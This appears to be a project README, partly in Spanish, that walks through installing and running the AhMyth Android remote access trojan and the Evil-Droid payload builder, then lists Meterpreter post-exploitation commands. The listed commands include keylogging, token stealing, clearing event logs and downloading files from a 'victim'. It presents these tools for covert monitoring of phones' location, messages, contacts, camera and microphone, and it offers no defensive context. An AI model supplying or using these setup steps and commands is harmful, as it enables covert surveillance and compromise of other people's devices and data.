# AhMyth herramienta de acceso remoto (RAT)

Características:

Monitoreo de ubicación geográfica, módulos de SMS, visor de listas de contactos, administrador de archivos, instantáneas de cámara, micrófono grabadora.. etc

Multiplataforma disponible para Linux, Windows y Apple OS

Tiene 2 partes:

Servidor: aplicación de escritorio basada en framework electron (panel de control)

Cliente: aplicación de Android (backdoor)

### Instalacion manual:

Prerequisitos:

``````console

curl -sL https://deb.nodesource.com/setup_9.x | sudo -E bash
sudo apt-get install -y nodejs

``````

Instalar electron:

``````console

git clone https://github.com/electron/electron-quick-start
cd electron-quick-start
npm install
npm start
``````

Instalacion y puesta en marcha:

``````console
git clone https://github.com/AhMyth/AhMyth-Android-RAT.git
cd AhMyth-Android-RAT
cd AhMyth-Android-Server
npm start


``````

Binarios para la instalacion:

[Binarios](https://github.com/AhMyth/AhMyth-Android-RAT/releases)




![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ah/ah1.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ah/ah2.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ah/ah3.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ah/ah5.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ah/ah6.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ah/ah7.png)




### Evil Droid 


Download the tool from github
``````console
git clone https://github.com/M4sc3r4n0/Evil-Droid.git
``````

Set script execution permission
``````console  
cd Evil-Droid
chmod +x evil-droid
``````


Run Evil-Droid Framework
``````console
./evil-droid
``````	   

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/spy/8.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/spy/7.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/spy/9.png)


La apk se transfiere al terminal android, y al instalarse:


![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/spy/9.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/spy/10.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/spy/11.png)



### METERPRETER ANDROID COMMANDS


Core Commands
``````console
? - help menu
background - moves the current session to the background
bgkill - kills a background meterpreter script
bglist - provides a list of all running background scripts
bgrun - runs a script as a background thread
channel - displays active channels
close - closes a channel
exit - terminates a meterpreter session
help - help menu
interact - interacts with a channel
irb - go into Ruby scripting mode
migrate - moves the active process to a designated PID
quit - terminates the meterpreter session
read - reads the data from a channel
run - executes the meterpreter script designated after it
use - loads a meterpreter extension
write - writes data to a channel
``````

File System Commands
``````console
cat - read and output to stdout the contents of a file
cd - change directory on the victim
del - delete a file on the victim
download - download a file from the victim system to the attacker system
edit - edit a file with vim
getlwd - print the local directory
getwd - print working directory
lcd - change local directory
lpwd - print local directory
ls - list files in current directory
mkdir - make a directory on the victim system
pwd - print working directory
rm - delete a file
rmdir - remove directory on the victim system
upload - upload a file from the attacker system to the victim
``````

Networking Commands
``````console
ipconfig - displays network interfaces with key information including IP address, etc.
portfwd - forwards a port on the victim system to a remote service
route - view or modify the victim routing table
``````

System Commands
``````console
clearav - clears the event logs on the victim's computer
drop_token - drops a stolen token
execute - executes a command
getpid - gets the current process ID (PID)
getprivs - gets as many privileges as possible
getuid - get the user that the server is running as
kill - terminate the process designated by the PID
ps - list running processes
reboot - reboots the victim computer
reg - interact with the victim's registry
rev2self - calls RevertToSelf() on the victim machine
shell - opens a command shell on the victim machine
shutdown - shuts down the victim's computer
steal_token - attempts to steal the token of a specified (PID) process
sysinfo - gets the details about the victim computer such as OS and name
``````

User Interface Commands
``````console
enumdesktops - lists all accessible desktops
getdesktop - get the current meterpreter desktop
idletime - checks to see how long since the victim system has been idle
keyscan_dump - dumps the contents of the software keylogger
keyscan_start - starts the software keylogger when associated with a process such as Word or browser
keyscan_stop - stops the software keylogger
screenshot - grabs a screenshot of the meterpreter desktop
set_desktop - changes the meterpreter desktop
uictl - enables control of some of the user interface components
``````










